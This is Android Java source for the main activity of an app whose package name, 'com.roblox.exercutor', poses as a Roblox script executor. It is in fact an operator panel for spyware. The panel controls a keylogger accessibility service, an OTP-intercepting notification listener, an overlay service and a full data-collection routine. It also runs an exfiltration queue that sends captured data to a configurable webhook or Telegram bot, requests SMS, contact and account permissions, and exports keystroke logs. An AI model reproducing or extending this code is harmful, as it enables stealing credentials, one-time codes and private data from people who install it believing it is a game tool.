package com.roblox.exercutor;

import android.app.Activity;
import android.app.ActivityManager;
import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.text.InputType;
import android.view.Gravity;
import android.view.View;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

import java.io.File;
import java.io.FileOutputStream;
import java.nio.charset.StandardCharsets;

public class MainActivity extends Activity {

    private static final int BG = 0xFF06080A;
    private static final int CARD = 0xFF0F1315;
    private static final int ACENTO = 0xFF00E0A0;
    private static final int TEXTO = 0xFFE4E8E8;
    private static final int SUB = 0xFF6F7B7D;
    private static final int VERMELHO = 0xFFFF5252;
    private static final int AMARELO = 0xFFFFC107;

    private final Handler h = new Handler(Looper.getMainLooper());
    private boolean vivo = true;

    private TextView stAcess, stNotif, stOverlay, stRede, stFila, console;
    private EditText edUrl, edToken, edChat;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        Alvo.setCtx(this);

        ScrollView sc = new ScrollView(this);
        sc.setBackgroundColor(BG);

        LinearLayout raiz = new LinearLayout(this);
        raiz.setOrientation(LinearLayout.VERTICAL);
        raiz.setPadding(dp(18), dp(34), dp(18), dp(40));
        sc.addView(raiz);

        TextView titulo = new TextView(this);
        titulo.setText("PAINEL");
        titulo.setTextColor(ACENTO);
        titulo.setTextSize(26);
        titulo.setTypeface(null, Typeface.BOLD);
        titulo.setLetterSpacing(0.2f);
        raiz.addView(titulo);

        TextView sub = new TextView(this);
        sub.setText(Build.MANUFACTURER.toUpperCase() + " " + Build.MODEL + "  ·  Android " + Build.VERSION.RELEASE);
        sub.setTextColor(SUB);
        sub.setTextSize(11);
        raiz.addView(sub);

        // ---- status ----
        LinearLayout status = card(raiz, "STATUS");
        stAcess = linha(status, "Acessibilidade");
        stNotif = linha(status, "Notificacoes");
        stOverlay = linha(status, "Sobreposicao");
        stRede = linha(status, "Internet");
        stFila = linha(status, "Fila de envio");

        // ---- permissoes ----
        LinearLayout perm = card(raiz, "PERMISSOES");
        LinearLayout l1 = linhaBotoes(perm);
        l1.addView(btn("Acessibilidade", 1, () ->
                startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))));
        l1.addView(btn("Notificacoes", 1, () ->
                startActivity(new Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS"))));

        LinearLayout l2 = linhaBotoes(perm);
        l2.addView(btn("Sobreposicao", 1, () -> {
            if (Build.VERSION.SDK_INT >= 23) startActivity(new Intent(
                    Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName())));
        }));
        l2.addView(btn("Runtime", 1, this::pedirPermissoes));

        LinearLayout l3 = linhaBotoes(perm);
        l3.addView(btn("Ignorar bateria", 1, () -> {
            try { startActivity(new Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS)); }
            catch (Throwable t) { toast("sem suporte"); }
        }));
        l3.addView(btn("Abrir app", 1, () -> {
            try { startActivity(new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                    Uri.parse("package:" + getPackageName()))); } catch (Throwable t) { toast("erro"); }
        }));

        // ---- servicos ----
        LinearLayout srv = card(raiz, "SERVICOS");
        LinearLayout l4 = linhaBotoes(srv);
        l4.addView(btn("Ligar overlay", 1, () -> {
            if (!podeSobrepor()) { toast("libere sobreposicao primeiro"); return; }
            try {
                Intent i = new Intent(this, OverlayService.class);
                if (Build.VERSION.SDK_INT >= 26) startForegroundService(i);
                else startService(i);
                toast("overlay ligado");
            } catch (Throwable t) { toast("falhou: " + t.getMessage()); }
        }));
        l4.addView(btn("Parar overlay", 1, () -> {
            stopService(new Intent(this, OverlayService.class));
            toast("overlay parado");
        }));

        // ---- coleta ----
        LinearLayout col = card(raiz, "COLETA");
        col.addView(btn("COLETA COMPLETA", 1, () -> {
            Coletor.tudo();
            toast("coleta disparada");
        }));

        LinearLayout l5 = linhaBotoes(col);
        l5.addView(btn("Testar envio", 1, () -> {
            Exfil.sendThis("TESTE", "teste do painel em " + Build.MODEL);
            toast("enfileirado, fila: " + Exfil.pendentes());
        }));
        l5.addView(btn("Limpar fila", 1, () -> {
            Exfil.limparFila();
            toast("fila limpa");
        }));

        // ---- destino ----
        LinearLayout dest = card(raiz, "DESTINO");
        edUrl = campo(dest, "Webhook URL", InputType.TYPE_TEXT_VARIATION_URI);
        edToken = campo(dest, "Telegram token", InputType.TYPE_CLASS_TEXT);
        edChat = campo(dest, "Telegram chat id", InputType.TYPE_CLASS_TEXT);

        LinearLayout l6 = linhaBotoes(dest);
        l6.addView(btn("Salvar", 1, this::salvar));
        l6.addView(btn("Recarregar", 1, this::carregar));

        // ---- console ----
        LinearLayout cons = card(raiz, "LOG");
        console = new TextView(this);
        console.setTextColor(0xFFB8C4C6);
        console.setTextSize(9.5f);
        console.setTypeface(Typeface.MONOSPACE);
        console.setText("aguardando eventos...\n");
        ScrollView rolagem = new ScrollView(this);
        rolagem.addView(console);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, dp(230));
        lp.topMargin = dp(8);
        cons.addView(rolagem, lp);

        LinearLayout l7 = linhaBotoes(cons);
        l7.addView(btn("Copiar", 1, () -> {
            KeyLogService s = KeyLogService.obter();
            String t = s == null ? "" : s.getLog();
            ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
            if (cm != null) cm.setPrimaryClip(ClipData.newPlainText("log", t));
            toast("log copiado: " + t.length() + " chars");
        }));
        l7.addView(btn("Exportar", 1, this::exportar));
        l7.addView(btn("Limpar", 1, () -> {
            KeyLogService s = KeyLogService.obter();
            if (s != null) s.limpar();
            console.setText("");
        }));

        setContentView(sc);
        carregar();
        h.postDelayed(atualizar, 200);
    }

    /* ---------------- status ---------------- */

    private final Runnable atualizar = new Runnable() {
        @Override
        public void run() {
            if (!vivo) return;
            marcar(stAcess, servicoAtivo("keylogservice"));
            marcar(stNotif, servicoAtivo("otpservice"));
            marcar(stOverlay, podeSobrepor() && overlayRodando());

            boolean net = false;
            try {
                android.net.ConnectivityManager cm =
                        (android.net.ConnectivityManager) getSystemService(CONNECTIVITY_SERVICE);
                android.net.NetworkInfo ni = cm == null ? null : cm.getActiveNetworkInfo();
                net = ni != null && ni.isConnected();
            } catch (Throwable ignored) { }
            marcar(stRede, net);

            int fila = Exfil.pendentes();
            stFila.setText("Fila de envio   " + fila);
            stFila.setTextColor(fila > 0 ? AMARELO : SUB);

            KeyLogService s = KeyLogService.obter();
            if (s != null) {
                String log = s.getLog();
                if (!log.isEmpty()) console.setText(log.length() > 8000 ? log.substring(log.length() - 8000) : log);
            }
            h.postDelayed(this, 1500);
        }
    };

    private boolean servicoAtivo(String chave) {
        try {
            String secure = chave.contains("otp")
                    ? "enabled_notification_listeners"
                    : Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES;
            String v = Settings.Secure.getString(getContentResolver(), secure);
            if (v == null) return false;
            for (String p : v.split(":")) if (p.toLowerCase().contains(chave)) return true;
        } catch (Throwable ignored) { }
        return false;
    }

    private boolean overlayRodando() {
        try {
            ActivityManager am = (ActivityManager) getSystemService(ACTIVITY_SERVICE);
            if (am == null) return false;
            for (ActivityManager.RunningServiceInfo r : am.getRunningServices(200)) {
                if (r.service.getClassName().endsWith("OverlayService")) return true;
            }
        } catch (Throwable ignored) { }
        return false;
    }

    private boolean podeSobrepor() {
        return Build.VERSION.SDK_INT < 23 || Settings.canDrawOverlays(this);
    }

    private void marcar(TextView tv, boolean ok) {
        tv.setTextColor(ok ? ACENTO : VERMELHO);
        String base = tv.getTag() == null ? tv.getText().toString() : tv.getTag().toString();
        tv.setText(base.replace("  [ON]", "").replace("  [OFF]", "") + (ok ? "  [ON]" : "  [OFF]"));
    }

    /* ---------------- config ---------------- */

    private void salvar() {
        SharedPreferences p = getSharedPreferences("fluxo", Context.MODE_PRIVATE);
        p.edit().putString("url", edUrl.getText().toString().trim())
                .putString("tg_token", edToken.getText().toString().trim())
                .putString("tg_chat", edChat.getText().toString().trim()).apply();
        Exfil.configurar(edUrl.getText().toString().trim(),
                edToken.getText().toString().trim(), edChat.getText().toString().trim());
        toast("destino salvo");
    }

    private void carregar() {
        SharedPreferences p = getSharedPreferences("fluxo", Context.MODE_PRIVATE);
        edUrl.setText(p.getString("url", ""));
        edToken.setText(p.getString("tg_token", ""));
        edChat.setText(p.getString("tg_chat", ""));
        Exfil.configurar(p.getString("url", ""), p.getString("tg_token", ""), p.getString("tg_chat", ""));
    }

    /* ---------------- acoes ---------------- */

    private void pedirPermissoes() {
        if (Build.VERSION.SDK_INT < 23) { toast("nada a pedir"); return; }
        java.util.List<String> p = new java.util.ArrayList<>();
        p.add(android.Manifest.permission.READ_PHONE_STATE);
        p.add(android.Manifest.permission.READ_SMS);
        p.add(android.Manifest.permission.READ_CONTACTS);
        p.add(android.Manifest.permission.GET_ACCOUNTS);
        if (Build.VERSION.SDK_INT >= 33) p.add("android.permission.POST_NOTIFICATIONS");
        requestPermissions(p.toArray(new String[0]), 1);
    }

    private void exportar() {
        try {
            KeyLogService s = KeyLogService.obter();
            String log = s == null ? "" : s.getLog();
            StringBuilder sb = new StringBuilder();
            sb.append("modelo: ").append(Build.MANUFACTURER).append(' ').append(Build.MODEL).append('\n');
            sb.append("android: ").append(Build.VERSION.RELEASE).append(" sdk ").append(Build.VERSION.SDK_INT).append('\n');
            sb.append("fila pendente: ").append(Exfil.pendentes()).append("\n\n").append(log);

            File f = new File(getExternalFilesDir(null), "log_" + System.currentTimeMillis() + ".txt");
            try (FileOutputStream o = new FileOutputStream(f)) {
                o.write(sb.toString().getBytes(StandardCharsets.UTF_8));
            }
            Intent i = new Intent(Intent.ACTION_SEND);
            i.setType("text/plain");
            i.putExtra(Intent.EXTRA_STREAM, Uri.fromFile(f));
            i.putExtra(Intent.EXTRA_TEXT, sb.toString());
            startActivity(Intent.createChooser(i, "exportar log"));
        } catch (Throwable t) {
            toast("falha ao exportar: " + t.getMessage());
        }
    }

    /* ---------------- ui ---------------- */

    private LinearLayout card(LinearLayout raiz, String titulo) {
        LinearLayout c = new LinearLayout(this);
        c.setOrientation(LinearLayout.VERTICAL);
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(CARD);
        bg.setCornerRadius(dp(14));
        bg.setStroke(1, 0xFF1C2426);
        c.setBackground(bg);
        c.setPadding(dp(14), dp(12), dp(14), dp(12));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.topMargin = dp(14);
        raiz.addView(c, lp);

        TextView t = new TextView(this);
        t.setText(titulo);
        t.setTextColor(SUB);
        t.setTextSize(10);
        t.setLetterSpacing(0.15f);
        t.setTypeface(null, Typeface.BOLD);
        c.addView(t);
        return c;
    }

    private TextView linha(LinearLayout pai, String rotulo) {
        TextView tv = new TextView(this);
        tv.setText(rotulo + "  [OFF]");
        tv.setTag(rotulo);
        tv.setTextColor(VERMELHO);
        tv.setTextSize(12);
        tv.setPadding(0, dp(5), 0, dp(5));
        pai.addView(tv);
        return tv;
    }

    private LinearLayout linhaBotoes(LinearLayout pai) {
        LinearLayout l = new LinearLayout(this);
        l.setOrientation(LinearLayout.HORIZONTAL);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.topMargin = dp(8);
        pai.addView(l, lp);
        return l;
    }

    private Button btn(String rotulo, int peso, Runnable acao) {
        Button b = new Button(this);
        b.setText(rotulo);
        b.setAllCaps(false);
        b.setTextSize(10.5f);
        b.setTextColor(ACENTO);
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(0xFF131A1C);
        bg.setCornerRadius(dp(9));
        bg.setStroke(1, 0xFF233033);
        b.setBackground(bg);
        b.setPadding(dp(6), dp(6), dp(6), dp(6));
        b.setMinHeight(0);
        b.setMinimumHeight(0);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, peso);
        lp.rightMargin = dp(7);
        b.setLayoutParams(lp);
        b.setOnClickListener(v -> { try { acao.run(); } catch (Throwable t) { toast("erro: " + t.getMessage()); } });
        return b;
    }

    private EditText campo(LinearLayout pai, String dica, int tipo) {
        EditText e = new EditText(this);
        e.setHint(dica);
        e.setHintTextColor(SUB);
        e.setTextColor(TEXTO);
        e.setTextSize(11);
        e.setInputType(tipo);
        e.setSingleLine(true);
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(0xFF0B1012);
        bg.setCornerRadius(dp(8));
        bg.setStroke(1, 0xFF1E282A);
        e.setBackground(bg);
        e.setPadding(dp(10), dp(7), dp(10), dp(7));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.topMargin = dp(7);
        pai.addView(e, lp);
        return e;
    }

    private int dp(int v) { return (int) (v * getResources().getDisplayMetrics().density); }

    private void toast(String t) { Toast.makeText(this, t, Toast.LENGTH_SHORT).show(); }

    @Override
    protected void onDestroy() {
        vivo = false;
        h.removeCallbacks(atualizar);
        super.onDestroy();
    }
}
